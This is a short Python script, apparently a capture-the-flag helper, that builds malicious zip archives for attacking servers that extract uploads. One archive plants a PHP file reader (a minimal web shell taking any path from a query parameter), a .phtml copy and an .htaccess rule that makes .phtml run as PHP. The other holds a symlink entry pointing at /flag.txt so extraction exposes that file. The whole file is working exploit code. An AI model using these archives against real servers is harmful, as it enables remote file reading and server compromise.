"""Build archives that drop server-side code when the server extracts them.

If uploads are unzipped into a web-served folder, a .php (or .jsp, .phtml)
inside the zip may run. When exec is blocked ("Cannot fork"), stick to file
reads. Also builds a symlink variant: a zip entry that is a symlink to
/flag.txt, which some extractors keep, so fetching it reads the target.
"""
import io
import stat
import sys
import zipfile

READER = b"<?php echo @file_get_contents($_GET['f'] ?? '/flag.txt'); ?>"


def php_zip(name="r.php"):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr(name, READER)
        z.writestr("r.phtml", READER)
        z.writestr(".htaccess", b"AddType application/x-httpd-php .phtml\n")
    return buf.getvalue()


def symlink_zip(target="/flag.txt", name="link.txt"):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        info = zipfile.ZipInfo(name)
        info.create_system = 3                      # unix
        info.external_attr = (stat.S_IFLNK | 0o777) << 16
        z.writestr(info, target)
    return buf.getvalue()


if __name__ == "__main__":
    open("php.zip", "wb").write(php_zip())
    open("symlink.zip", "wb").write(symlink_zip(*(sys.argv[1:2] or ["/flag.txt"])))
    print("wrote php.zip and symlink.zip")
